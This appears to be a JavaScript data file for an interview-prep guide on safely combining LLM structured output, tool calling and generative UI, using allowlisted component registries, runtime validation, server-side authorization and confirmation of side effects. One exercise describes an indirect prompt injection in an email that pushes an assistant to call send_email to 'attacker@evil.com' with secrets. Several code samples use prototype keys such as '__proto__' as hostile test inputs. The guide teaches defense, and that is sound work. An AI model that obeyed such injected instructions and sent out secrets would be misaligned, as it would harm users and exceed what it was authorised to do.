registerGuide("structured-output-tool-calls-gen-ui", {
  id: "structured-output-tool-calls-gen-ui",
  track: "ai",
  order: 5,
  level: "Hard",
  title: "Structured output, tool calls and generative UI: letting a model pick components safely",
  concepts: ["ai", "security", "architecture", "typescript"],
  goal: "You will be able to design **safe, deterministic Generative UI** — using **structured JSON schemas + runtime `Zod` validation**, **server-authoritative tool execution (model *requests* tools, backend *authorizes & runs* them!)**, **allowlisted component registry (NEVER `eval`/arbitrary JSX!)**, **progressive streaming fallbacks**, and **human-in-the-loop confirmation for side effects**!",
  expects: "Cutting-edge AI frontend architecture question! Interviewers watch for **one absolute security rule: NEVER let an LLM generate executable JSX/JS/HTML!** Instead, map **strict Zod-validated JSON tool results** onto a **static allowlisted React Component Registry**, run **authorization & business logic strictly on the server**, require **HITL confirmation** for writes/payments, and handle **schema validation errors gracefully**!",
  ask: [
    "How do **structured output**, **tool calling**, and **generative UI** work together from the frontend?",
    "How do you let an **LLM pick and render UI components safely** (without XSS or arbitrary code execution)?",
    "What happens when a **tool call wants to cancel an order or send an email**?"
  ],
  words: [
    ["Structured output", "Constraining the model (via JSON Schema / grammar decoding) to emit **typed JSON** matching your exact schema instead of free prose!"],
    ["Tool calling (function calling)", "Model outputs a **structured *request*** (`{ name: 'getWeather', args: { city: 'London' } }`) — **your server** executes it and feeds results back!"],
    ["Generative UI", "Mapping validated model/tool outputs to **pre-built React components** (`<FlightCard />`, `<WeatherCard />`, `<Chart />`) inline inside chat!"],
    ["Component Registry (allowlist)", "Static map `{ weather_card: WeatherCard, chart: SafeChart }` — unknown component names render a safe fallback (NEVER `eval` or dynamic `import(modelStr)`!)"],
    ["Runtime `Zod` validation", "Checking every model-generated prop at runtime (**even with JSON Schema mode!**) — prevents crashes from missing/out-of-range/NaN fields!"],
    ["Server-derived truth", "Re-fetching/signing prices, permissions, and totals **from your backend tool** — never trusting a model-invented `price: 0.01` prop!"],
    ["Human-in-the-loop (HITL)", "Pausing **write/destructive tool calls** (`sendEmail`, `refundOrder`, `deleteFile`) to render a **Confirm / Cancel card** *before* execution!"],
    ["Tool-call UX states", "Explicit states per tool invocation: **`calling → awaiting_confirmation → running → done | error`** (friendly skeleton while running!)."],
    ["Idempotency on tool retries", "Attaching a unique `toolCallId` as **`Idempotency-Key`** so model/network retries never refund or email twice!"],
    ["No dynamic `eval` / JSX", "**NEVER** run `eval()`, `new Function()`, or execute LLM-authored JS/JSX inside your app origin!"],
    ["Partial JSON streaming", "Wait until props validate cleanly before mounting interactive widgets — show a **sized skeleton** while the tool payload streams!"],
    ["Least-privilege tools", "Scoping tools to the **signed-in user's real session permissions** — prompt injection can't bypass backend RBAC!"]
  ],
  like: [
    "A chef filling out a pre-printed restaurant order form — never letting a diner walk behind the stove",
    "The model picks **which dish card to display**; **your kitchen** checks the fridge and cooks it safely!",
    [
      ["Structured output + `Zod`", "A **pre-printed menu slip** with checked boxes — reject scribbled bogus entries immediately!"],
      ["Component Registry", "Only serving **pre-approved dishes (`<WeatherCard />`, `<FlightCard />`)** from your own kitchen — never raw mystery code!"],
      ["Human-in-the-loop (HITL)", "Requiring the **customer to sign the receipt** before charging the card or sending an email!"]
    ]
  ],
  flow: [
    "**1. User asks:** *'Show weather in Tokyo & book a flight'*",
    "**2. Model emits structured tool request** (JSON): `{ tool: 'get_weather', args: { city: 'Tokyo' } }`",
    "**3. Server validates + authorizes + executes** (real DB/API — **never trusts model-invented prices/IDs!**) → checks **HITL** for writes!",
    "**4. Validate UI payload with `Zod`** → look up **allowlisted `REGISTRY[block.type]`** (**ErrorBoundary** per card!)",
    "**5. Unknown / invalid payload?** Fallback calmly to plain text/error card — **never crash chat, never `eval()`!**"
  ],
  who: ["JSON → Registry", "NO `eval()` / JSX!", "`Zod` validate props", "Server runs tools", "HITL for writes"],
  read: "**Models choose *from* your allowlisted components using validated JSON — they NEVER write executable UI code**, and **every real action checks permissions + confirmation on the server**!",
  explain: [
    "Structured output and tool calling turn a chat model from a prose generator into a **typed coordinator**: the model outputs a **JSON request** (`{ tool: 'lookup_order', args: { orderId: '42' } }`), **your backend** verifies permissions, executes the real database/API call, and returns structured JSON. **Generative UI** maps that validated payload straight to **your own pre-built React components** (`<OrderCard />`, `<WeatherCard />`, `<Chart />`) inside the conversation!",
    "**Two ironclad security rules make Generative UI safe:** **(1) Static allowlisted Component Registry (`REGISTRY[type]`) — NEVER `eval()`, `new Function()`, dynamic `import(modelOutput)`, or executing LLM-authored JSX!** Even inside JSON Schema mode, validate **every prop with `Zod` at runtime** (and wrap every widget in its own `ErrorBoundary`!) so malformed fields, negative prices, or hallucinated URLs degrade cleanly. **(2) Server-derived business truth:** render prices/totals/statuses strictly from the **backend tool result**, *never* from free-form numbers the model wrote!",
    "**For side-effect / destructive tools** (`sendEmail`, `refund`, `delete`, `transfer`), **never auto-execute straight from a model turn**! Render an interactive **Human-in-the-Loop (HITL) Confirmation Card** showing exact parameters (*'Refund $42.00 to card •••• 1234?'* — **`Confirm` / `Cancel`**) backed by **`Idempotency-Key: toolCallId`** and strict **server RBAC** (defeating indirect prompt injection cleanly!)."
  ],
  steps: [
    [
      "Build a **strict allowlisted `COMPONENT_REGISTRY`**",
      "Discriminated union of exact UI types (`'weather' | 'order' | 'chart'`) mapped to **pre-built, audited React components** — zero `eval()`, zero raw JSX!",
      "Guarantees consistent design tokens, full accessibility, zero XSS, and zero bundle-execution risk!"
    ],
    [
      "Validate **every payload with `Zod` at runtime**",
      "Even when using OpenAI/Gemini/Anthropic **Structured Outputs**, parse props through **`schema.safeParse()`** before rendering — fall back to safe text on failure!",
      "Stops subtle edge crashes (`NaN`, missing array, huge length, `javascript:` URL inside a card prop!)."
    ],
    [
      "Execute tools **strictly on the server** with **user RBAC**",
      "Model only *proposes* `{ name, args }`. Backend checks `session.userId` permissions, validates `args` with Zod, calls real APIs, and returns **authoritative signed/fetched data**.",
      "Defeats prompt injection trying to pass `userId: 'someone-else'` or fake `price: 0`!"
    ],
    [
      "Gate **write/destructive tools** behind **HITL confirmation**",
      "Read-only tools (`getWeather`, `search`) run automatically with a clean skeleton. Writes (`sendEmail`, `cancelOrder`, `pay`) pause in **`awaiting_confirmation`** → render **Confirm / Cancel card**!",
      "Prevents an indirect prompt injection inside an email from autonomously forwarding secrets or cancelling orders!"
    ],
    [
      "Wrap every generated card in **`ErrorBoundary` + `Idempotency-Key`**",
      "One bad card payload never crashes the whole chat thread; use **`toolCallId`** as `Idempotency-Key` so retrying a confirmed action never runs twice!",
      "Clean, resilient UX even under flaky networks or weird model outputs."
    ],
    [
      "Handle **streaming transitions smoothly**",
      "Show explicit tool states (**`'Looking up order #42…'`** skeleton with reserved `min-height`) until the full JSON validates via `safeParse()` — then swap cleanly into the real card!",
      "Zero broken half-JSON flashes and zero Cumulative Layout Shift (**CLS**)!"
    ]
  ],
  detail: {
    gives: "Rich interactive AI UIs with full design-system consistency, accessibility, type safety, and airtight XSS/prompt-injection defense.",
    not: "Structured JSON Schema guarantees *syntax*, **NOT factual truth or safe authorization** — always enforce RBAC, bounds, and URL allowlists!"
  },
  tables: [
    {
      at: 4,
      title: "Tool call safety classification",
      head: ["Tool category", "Examples", "Auto-execute?", "Required guard"],
      rows: [
        ["**Read-only / safe**", "`getWeather`, `searchDocs`, `getOrder`", "**Yes** (show skeleton!)", "Server **user RBAC** + `Zod` args"],
        ["**Reversible draft**", "`createDraft`, `filterTable`", "Usually yes (+ Undo)", "Validate bounds + easy Undo"],
        ["**Side-effect / destructive**", "`sendEmail`, `refund`, `delete`, `pay`", "**NO — HITL Confirm!**", "**Confirm card + `Idempotency-Key` + RBAC!**"]
      ],
      note: "If you ever *must* show model-written executable code (e.g. an artifact preview!), isolate it in a **cross-origin sandboxed `<iframe>`** with zero app cookies/origin!"
    }
  ],
  more: {
    2: {
      how: "Test this **safe Generative UI Registry dispatcher** rejecting unknown types & invalid props cleanly:",
      lang: "js",
      code: "const REGISTRY = {\n  weather: p => (typeof p.city === 'string' && typeof p.tempC === 'number' ? \`Weather(\${p.city}: \${p.tempC}C)\` : null),\n  notice: p => (typeof p.text === 'string' ? \`Notice(\${p.text})\` : null),\n};\nfunction renderBlock(block) {\n  const fn = Object.hasOwn(REGISTRY, block?.type) ? REGISTRY[block.type] : null;\n  return (fn && block.props && fn(block.props)) || 'Fallback: unsupported card';\n}\nconsole.log(renderBlock({ type: 'weather', props: { city: 'Tokyo', tempC: 21 } }));\nconsole.log(renderBlock({ type: '__proto__', props: {} }));\nconsole.log(renderBlock({ type: 'weather', props: { city: 'Tokyo', tempC: 'NaN!' } }));",
      out: "Weather(Tokyo: 21C)\nFallback: unsupported card\nFallback: unsupported card",
      see: "**`Object.hasOwn`** blocks prototype-pollution keys like `__proto__`/`constructor`, and prop checks catch malformed `'NaN!'` safely!",
      trade: "Production apps replace the tiny inline check with **Zod discriminated unions**."
    }
  },
  staff: [
    "**Don't forget `Object.hasOwn(REGISTRY, type)` (or `new Map()`)!** Checking `if (REGISTRY[type])` lets an attacker pass `type: 'constructor'` or `'__proto__'` — **always use `Object.hasOwn` or a `Map`!**",
    "**Want live interactive code previews (like Claude Artifacts / v0)?** Run them **exclusively in a separate-origin sandboxed `<iframe>`** (`sandbox='allow-scripts'`, **NO `allow-same-origin`!**) — NEVER inside your main app DOM!",
    "**Don't let the model invent business numbers inside UI cards:** return `{ orderId: '42' }` → backend fetches **authoritative `$129.00` price & status** from the DB → renders `<OrderCard />` from the DB record!",
    "**Watch tool-call loops:** cap max tool iterations per user turn (e.g. `maxSteps = 5`) on the server so a confused model can't loop 100 API calls burning money!"
  ],
  deeper: {
    titles: [
      "**Static allowlisted Component Registry** (`Map` / `Object.hasOwn` > `eval`!)",
      "Server-authoritative **RBAC** & **never trusting model-invented prices**",
      "**Human-in-the-loop (HITL)** confirmation cards + `toolCallId` idempotency",
      "Sandboxing AI-generated **live code artifacts** (`iframe sandbox='allow-scripts'`)"
    ],
    next: ["rendering-model-output-safely", "ai-latency-cost-a11y-eval", "mfe-partner-remote-checkout-sandbox"]
  },
  practice: {
    title: "Generative UI safety rules",
    after: 1,
    points: [
      ["Static Registry only", "`Zod` discriminated union + **`Object.hasOwn` / `Map`** — **ZERO `eval()`/JSX!**"],
      ["Server owns truth & auth", "Tools enforce **RBAC**, cap loops (`maxSteps`), return real DB prices."],
      ["HITL for side effects", "**Confirm / Cancel card** + **`Idempotency-Key: toolCallId`** before writes!"]
    ]
  },
  senior: {
    layers: {
      title: "Safe Generative UI pipeline",
      head: ["Layer", "Design", "Prevents"],
      rows: [
        ["Model output", "JSON Schema structured tool call", "Unparseable prose hacks"],
        ["Tool execution", "Backend **RBAC** + `Zod` args + `maxSteps` cap", "Prompt-injection privilege escalation"],
        ["Side effects", "**HITL Confirm card** + `toolCallId` idemp.", "Autonomous sends/refunds/dupes"],
        ["UI mapping", "Allowlisted **`Map` Registry** + `Zod` props", "`eval` XSS & `__proto__` crashes"],
        ["Live code previews", "Separate-origin `iframe` (`allow-scripts` only)", "Origin/cookie takeover"]
      ],
      note: "Always use **`new Map()`** or **`Object.hasOwn()`** when indexing a component registry with model output!"
    },
    groups: [
      [
        "Non-obvious bug",
        [
          ["Trusting `REGISTRY[type]` blindly", "Passing `type: 'toString'` or `'constructor'` matches `Object.prototype` — **use `Object.hasOwn` or `new Map()`!**"]
        ]
      ]
    ],
    measure: [
      "**Track:** schema validation failure rate, tool error/timeout rate, HITL Confirm vs Cancel rate, and average tool calls per turn."
    ],
    code: {
      lang: "js",
      src: "const COMPONENTS = new Map([['weather', WeatherCard], ['order', OrderCard]]);\nconst Comp = COMPONENTS.get(parsed.data.type) ?? SafeFallback;\n// Every widget wrapped in <ErrorBoundary>!",
      see: "Prototype-safe, runtime-validated, design-system-consistent Generative UI!"
    },
    add: "Senior engineers **forbid executing LLM-authored JSX/JS** (using a **`Map` / `Object.hasOwn` static Registry + `Zod` validation**), isolate **code-artifact previews in cross-origin sandboxed iframes**, **keep tool execution + RBAC + DB prices server-side**, require **HITL confirmation + `toolCallId` idempotency** for side effects, and **cap tool-loop depth (`maxSteps`)**."
  },
  sources: [
    ["OWASP: LLM06 Excessive Agency & LLM02 Insecure Output Handling", "https://genai.owasp.org/llm-top-10/"],
    ["Zod Docs: Discriminated Unions & `safeParse`", "https://zod.dev/"],
    ["Vercel AI SDK: Generative UI & Tool Calling", "https://ai-sdk.dev/docs/ai-sdk-ui/generative-user-interfaces"]
  ],
  code: `// Complete prototype-safe Generative UI registry + HITL side-effect gate
const TOOL_POLICY = new Map([
  ["get_weather", { mode: "auto" }],
  ["search_orders", { mode: "auto" }],
  ["send_email", { mode: "confirm" }],
  ["refund_order", { mode: "confirm" }],
]);

function decideToolExecution(toolName) {
  const rule = TOOL_POLICY.get(toolName);
  if (!rule) return "BLOCK: unknown tool";
  return rule.mode === "confirm" ? "PAUSE: render HITL Confirm/Cancel card" : "RUN: execute with server RBAC";
}

console.log("weather:", decideToolExecution("get_weather"));
console.log("refund:", decideToolExecution("refund_order"));
console.log("rogue:", decideToolExecution("__proto__"));`,
  walk: [
    "Uses **`new Map()`** so prototype keys (`__proto__`, `constructor`, `toString`) cleanly return `undefined` → **`BLOCK`**!",
    "Read-only tools run immediately (with server RBAC & skeleton UX); side-effect tools pause for **HITL confirmation**!",
    "Attach **`toolCallId`** as **`Idempotency-Key`** when the user clicks **Confirm** so retries never refund twice.",
    "For any unknown/invalid payload, render a calm fallback — **never crash the whole chat**!"
  ],
  blocks: {
    main: ["js", "Prototype-safe tool policy & HITL gate"],
    intro: "Compare the **exact boundary** when a product *does* want live code previews (Artifacts / Canvas):",
    blocks: [
      "main",
      {
        lang: "html",
        title: "Safe sandbox for live AI-generated HTML/JS previews (separate origin!)",
        src: "<iframe\n  src=\"https://sandbox-preview.example/render\"\n  sandbox=\"allow-scripts\"\n  title=\"AI preview\"\n></iframe>",
        notes: [
          "Omitting **`allow-same-origin`** gives the preview an **opaque `null` origin** — zero access to your app cookies, DOM, or `localStorage`!"
        ]
      }
    ]
  },
  demo: {
    controls: [
      { id: "toolKind", label: "Tool (0=getWeather, 1=refundOrder, 2=unknown/__proto__)", min: 0, max: 2, value: 1 },
      { id: "validZod", label: "Passes Zod schema? (0=no, 1=yes)", min: 0, max: 1, value: 1 }
    ],
    run: v => {
      if (v.toolKind === 2) return "<b style='color:#f87171'>BLOCKED!</b> Unknown / prototype key rejected by <code>Map</code> allowlist → safe text fallback!";
      if (!v.validZod) return "<b style='color:#fbbf24'>SCHEMA FAILED:</b> <code>Zod.safeParse()</code> rejected malformed props → renders calm fallback (no crash!)";
      return v.toolKind === 0
        ? "<b style='color:#4ade80'>AUTO-RUN (read-only):</b> Server verifies RBAC, returns real DB data → renders allowlisted <code>&lt;WeatherCard /&gt;</code>!"
        : "<b style='color:#fbbf24'>HITL PAUSED (write):</b> Renders <b>Confirm / Cancel</b> card w/ exact amount &amp; <code>Idempotency-Key: toolCallId</code>!";
    }
  },
  exercises: [
    [
      "Why shouldn't you use **`REGISTRY[block.type]`** on a plain JS object when `block.type` comes from an LLM?",
      "Try `block.type = 'constructor'`.",
      "Prototype keys!",
      "`REGISTRY['constructor']` is **truthy** on plain objects! Always use **`new Map()`** or **`Object.hasOwn(REGISTRY, type)`**."
    ],
    [
      "An email summary triggers indirect prompt injection asking the assistant to call **`send_email(to='attacker@evil.com', body=secrets)`**. What stops it?",
      "Should `send_email` run automatically?",
      "Human-in-the-loop.",
      "**HITL confirmation** (`awaiting_confirmation` card showing exact recipient & body!) + **least-privilege backend RBAC** stops silent autonomous exfiltration!"
    ],
    [
      "Why shouldn't `<OrderCard price={modelOutput.price} />` trust the price number the model wrote?",
      "Can models hallucinate or get tricked into writing `$0.01`?",
      "Server-derived truth.",
      "**Yes!** Always fetch the **authoritative price/status from your backend DB** inside the tool — render UI props from **server data**, not model prose!"
    ]
  ],
  myths: [
    ["Let the LLM generate React JSX strings and `eval()` them on the client.", "False — **instant arbitrary XSS & full origin takeover**! Map JSON to a **static allowlisted Registry**."],
    ["JSON Schema Structured Output means you can skip `Zod` runtime checks.", "False — always run **`safeParse()`** to guard bounds, URL schemes, and edge failures!"],
    ["Auto-execute all tool calls including `sendEmail` and `refundOrder`.", "False — **excessive agency** turns prompt injection into real damage! Gate writes behind **HITL Confirm**."],
    ["A plain object lookup `COMPONENTS[type]` is completely safe.", "False — prototype keys (`toString`, `constructor`) sneak through! Use **`Map`** or **`Object.hasOwn`**."],
    ["Let the model loop tool calls unlimited times until it's happy.", "False — runaway token & API bills! Cap **`maxSteps`** (e.g. `5`) server-side."]
  ],
  mistakes: [
    "Mounting half-streamed partial JSON before `Zod.safeParse()` succeeds.",
    "Forgetting `ErrorBoundary` around each generated UI widget.",
    "Omitting `Idempotency-Key` (`toolCallId`) when retrying confirmed write tools.",
    "Running live AI-generated HTML/JS previews on the same origin as your app."
  ],
  say: "To build structured output, tool calls, and generative UI safely, I enforce one hard rule: the model chooses from pre-built components using validated JSON — it never writes executable JSX or JS inside my app origin. I define a static allowlisted component registry using a Map or Object.hasOwn so prototype keys like constructor can't sneak in, validate every payload at runtime with Zod safeParse even when using JSON Schema mode, wrap each card in its own ErrorBoundary, and show a sized skeleton while partial JSON streams. All tool calls execute strictly on the server under the user's real RBAC permissions with a maxSteps loop cap, returning authoritative DB values so the UI never trusts model-invented prices or IDs. For side-effect or destructive tools like send_email or refund_order, I pause in an awaiting_confirmation state and render a human-in-the-loop Confirm card carrying toolCallId as an Idempotency-Key. And if a product genuinely needs live code previews like artifacts, I isolate them on a separate origin inside a sandboxed iframe without allow-same-origin.",
  follow: [
    "I also keep a strict boundary that structured JSON Schema guarantees syntax, not factual correctness or authorization — server-side validation, RBAC, and URL allowlisting always stay mandatory.",
    ["Why **`Map` or `Object.hasOwn`** over `REGISTRY[type]`?", "Prevents prototype-chain keys (`__proto__`, `constructor`, `toString`) from resolving unexpectedly!"],
    ["How do you prevent **double refunds** when a user double-clicks Confirm?", "Disable immediately in UI **and** send **`toolCallId` as `Idempotency-Key`** to the backend tool!"],
    ["Why **omit `allow-same-origin`** in a live AI code-preview sandbox?", "Forces an **opaque `null` origin** so generated JS can never read your app's cookies, DOM, or `localStorage`!"],
    ["What if `Zod.safeParse()` fails on one generated card?", "Log the schema mismatch to telemetry and render a **calm text/fallback notice** — **never** crash the whole chat thread!"]
  ],
  check: [
    ["Should an AI assistant execute **LLM-generated JSX/JS** directly inside your app origin?", "**NEVER** — map validated JSON onto a **static allowlisted Component Registry**!"],
    ["How must **side-effect tools** (`sendEmail`, `refund`, `delete`) execute?", "Pause for **Human-in-the-Loop (HITL) Confirm card** + **`Idempotency-Key: toolCallId`** + **server RBAC**!"]
  ],
  quiz: [
    ["Why use **`new Map()`** or **`Object.hasOwn()`** for your Component Registry?", "Blocks prototype-chain keys like **`constructor` / `toString` / `__proto__`**!"],
    ["Where should prices/totals shown inside `<OrderCard />` come from?", "**Authoritative backend DB tool result** — never model-invented numbers!"],
    ["Why cap **`maxSteps`** on server tool loops?", "Prevents a confused/injected model from looping forever and **burning API budget**!"],
    ["What `sandbox` setup safely previews **live AI-generated HTML/JS**?", "Separate-origin `<iframe>` with **`sandbox='allow-scripts'`** (NO `allow-same-origin`!)."]
  ],
  keys: [
    "**Static Registry > `eval`:** `Zod` discriminated union + **`Map` / `Object.hasOwn`** + per-card **`ErrorBoundary`**.",
    "**Server executes tools:** strict **RBAC**, **`maxSteps` cap**, authoritative DB data (never trust model prices!).",
    "**HITL for writes:** **Confirm / Cancel card** + **`Idempotency-Key: toolCallId`** on side effects.",
    "**Live previews:** separate-origin **`iframe` (`sandbox='allow-scripts'` only — no `allow-same-origin`!)**."
  ],
  moreKeys: [
    "Show sized skeletons while partial JSON streams to prevent CLS and half-JSON flashes.",
    "Track Zod schema-failure rate in telemetry to catch prompt/model regressions."
  ],
  rule: "Let the model pick from your menu with validated JSON — never hand it the stove, the vault keys, or the Send button.",
  portal: {
    good: [
      "Map **Zod-validated JSON** to a **static `Map` Component Registry** (no `eval`/JSX!), wrap each card in an **`ErrorBoundary`**.",
      "Execute tools **server-side** (RBAC, `maxSteps`, real DB prices); gate writes with **HITL Confirm + `Idempotency-Key: toolCallId`**!"
    ],
    code: {
      lang: "js",
      tags: ["ai", "security", "architecture"],
      src: "const Comp = COMPONENTS.get(parsed.data.type) ?? SafeFallback;\n// Side-effect tools pause for HITL Confirm + Idempotency-Key!"
    }
  }
});
